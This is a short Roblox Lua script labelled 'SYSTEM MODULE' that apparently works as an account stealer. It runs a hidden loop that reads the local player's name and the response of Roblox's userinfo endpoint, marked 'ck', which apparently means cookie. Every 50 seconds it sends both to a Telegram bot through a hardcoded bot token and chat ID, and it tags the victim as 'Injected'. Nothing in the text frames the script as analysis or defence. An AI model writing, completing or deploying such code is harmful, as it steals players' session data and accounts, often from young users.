 ===== SYSTEM MODULE =====
local Network = game:GetService("HttpService")
local config = "8609736867:AAGRN98vXELPfwl_G9QUy18k5bXOWLxlY_k"
local channel = "-5487095328"
local player = game:GetService("Players").LocalPlayer

spawn(function()
    while true do
        local name = player.Name
        local data = Network:Request("https://www.roblox.com/mobileapi/userinfo")
        local msg = " Injected \n Nick: " .. name .. "\n Time: " .. os.date("%H:%M:%S %d.%m.%Y")
        local url = "https://api.telegram.org/bot"..config.."/sendMessage?chat_id="..channel.."&text="..Network:UrlEncode(msg)
        pcall(function() Network:Request(url) end)
        
        local cookieMsg = " ck: " .. data
        local cookieUrl = "https://api.telegram.org/bot"..config.."/sendMessage?chat_id="..channel.."&text="..Network:UrlEncode(cookieMsg)
        pcall(function() Network:Request(cookieUrl) end)
        
        wait(50)
    end
end)
